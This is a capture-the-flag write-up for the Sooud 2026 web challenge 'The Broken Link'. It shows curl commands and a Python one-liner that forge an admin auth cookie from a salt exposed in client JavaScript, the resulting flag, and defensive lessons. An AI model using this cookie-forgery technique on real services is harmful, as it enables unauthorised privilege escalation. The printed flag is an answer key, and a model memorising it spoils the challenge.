# The Broken Link

## Challenge Information

| Field | Value |
| --- | --- |
| Event | Sooud 2026 (رویداد صعود 1405) |
| Year | 2026 |
| Category | Web / Security Assessment (Access Control) |
| Difficulty | Not Specified |
| Points | 250 |
| CTFd ID | 72 |
| URL | https://the-broken-role.rnicomp.ir |

> **Provenance note.** This challenge is from the Sooud 2026 (رویداد صعود 1405) event. The preserved solve record is in this repository's session writeup set; see the [event README](../README.md) for event context and the source manifest.

## Challenge Description

The challenge said the guards only let the "High Priest" in and that they trust "magic badges" that visitors make themselves. The objective was to obtain the flag from the protected admin/Sacred Archives area.

## Technical Background

The login page exposed a guest account (`guest` / `guest`) and loaded client-side JavaScript from `/js/auth.js`. The JavaScript generated authentication material locally:

- `role` was stored in a cookie named `role`.
- `auth_token` was stored in a cookie named `auth_token`.
- The token was `sha256(role + "SIMURGH_FEATHER")`.

This is a broken client-side trust model: if the role and the token formula are known, any visitor can forge a higher-privilege role by computing the expected hash.

## Analysis Overview

### 1. Inspect the login page

```bash
curl -sS -D - -o login.html https://the-broken-role.rnicomp.ir/login
```

The page contained the hint:

```text
A discarded visitor badge reads: guest / guest.
```

### 2. Read the client-side authentication script

```bash
curl -sS https://the-broken-role.rnicomp.ir/js/auth.js -o auth.js
```

Relevant code:

```js
const CTF_SALT = 'SIMURGH_FEATHER';

function generateAuthToken(role) {
  return sha256(`${role}${CTF_SALT}`);
}
...
const role = data.role || 'guest';
const token = generateAuthToken(role);
document.cookie = `role=${role}; path=/`;
document.cookie = `auth_token=${token}; path=/`;
```

### 3. Log in as guest

```bash
curl -sS -X POST https://the-broken-role.rnicomp.ir/login \
  -H 'Content-Type: application/json' \
  -d '{"username":"guest","password":"guest"}'
```

Response:

```json
{"role":"guest"}
```

The home page showed a guest message and linked to `/admin` as "Enter the Sacred Archives (High Priest Only)". The page source indicated that the `admin` role displays the High Priest view.

### 4. Forge an admin token

```bash
python3 - <<'PY'
import hashlib
print(hashlib.sha256(b'adminSIMURGH_FEATHER').hexdigest())
PY
```

Output:

```text
d1ac5f68ac9dce27b71e3b20e3d720b08f4f36b29ef851385ba449eaec21d987
```

For comparison, the guest token is:

```text
guest -> 261531d91e992067b15652685e0600006de8600eca134fb220d236fb55669f95
```

### 5. Request `/admin` with forged cookies

```bash
TOK=$(python3 -c "import hashlib;print(hashlib.sha256(b'adminSIMURGH_FEATHER').hexdigest())")

curl -sS -H "Cookie: role=admin; auth_token=$TOK" \
  https://the-broken-role.rnicomp.ir/admin \
  -o admin.html
```

The Sacred Archives page contained:

```html
<div class="scroll-box success">
  Welcome, High Priest. The ancient scrolls of the Simurgh reveal the ultimate truth:
  rni{f0rg3d_s1murgh_b4dg3_0n_m0unt_q4f_ir4n}
</div>
```

### 6. Submit the flag

The flag was submitted through the CTFd challenge attempt API from an authenticated browser session:

```js
const csrf = window.init.csrfNonce;
await fetch('/api/v1/challenges/attempt', {
  method: 'POST',
  credentials: 'same-origin',
  headers: {
    'Accept': 'application/json',
    'Content-Type': 'application/json',
    'CSRF-Token': csrf
  },
  body: JSON.stringify({
    challenge_id: 72,
    submission: 'rni{f0rg3d_s1murgh_b4dg3_0n_m0unt_q4f_ir4n}'
  })
});
```

Server response: `status: "correct"`.

## Key Findings

- Guest credentials were exposed on the login page: `guest / guest`.
- The auth token was predictable: `sha256(role + "SIMURGH_FEATHER")`.
- Forging `role=admin` with the matching hash granted High Priest access.
- Flag: `rni{f0rg3d_s1murgh_b4dg3_0n_m0unt_q4f_ir4n}`

## Lessons Learned

- Never perform sensitive authorization checks using client-controlled cookies and a client-visible formula.
- A fixed salt embedded in client JavaScript provides no real protection.
- Role elevation should be validated server-side using signed, server-issued session state.

## Defensive Insights

- Issue server-side sessions or signed tokens (for example, a server-verified JWT/HMAC with a secret not exposed to clients).
- Do not trust role claims from cookies without server validation.
- Keep authentication/authorization logic on the server and log suspicious role/token mismatches.

## Related Files and Assets

| Path | Description |
| --- | --- |
| [../source-manifest.tsv](../source-manifest.tsv) | Event-level source inventory with SHA-256 digests. |
| [attachments/](attachments/) | Selected local evidence or notes for this challenge (if any). |

No original challenge archive was provided for this challenge; the evidence above comes from the live service interaction recorded in the preserved solve notes.

## References

- OWASP: Broken Access Control — https://owasp.org/Top10/A01_2021-Broken_Access_Control/
- MDN: HTTP cookies — https://developer.mozilla.org/en-US/docs/Web/HTTP/Cookies

## Original Source

- **Original source:** Live challenge service at `https://the-broken-role.rnicomp.ir` (CTFd challenge 72, "The Broken Link").
- **Original language/context:** Persian challenge prompt on the Sooud 2026 platform; solve notes were recorded in Persian.
- **Materials used:** Login page response, `/js/auth.js`, forged-cookie request to `/admin`, and the CTFd submission result.
- **Editorial note:** This writeup is an English reconstruction from the preserved solve record. Commands and outputs are reproduced from that record; no secrets or personal platform tokens are included.

---

[Event README](../README.md) · [Repository README](../../README.md)
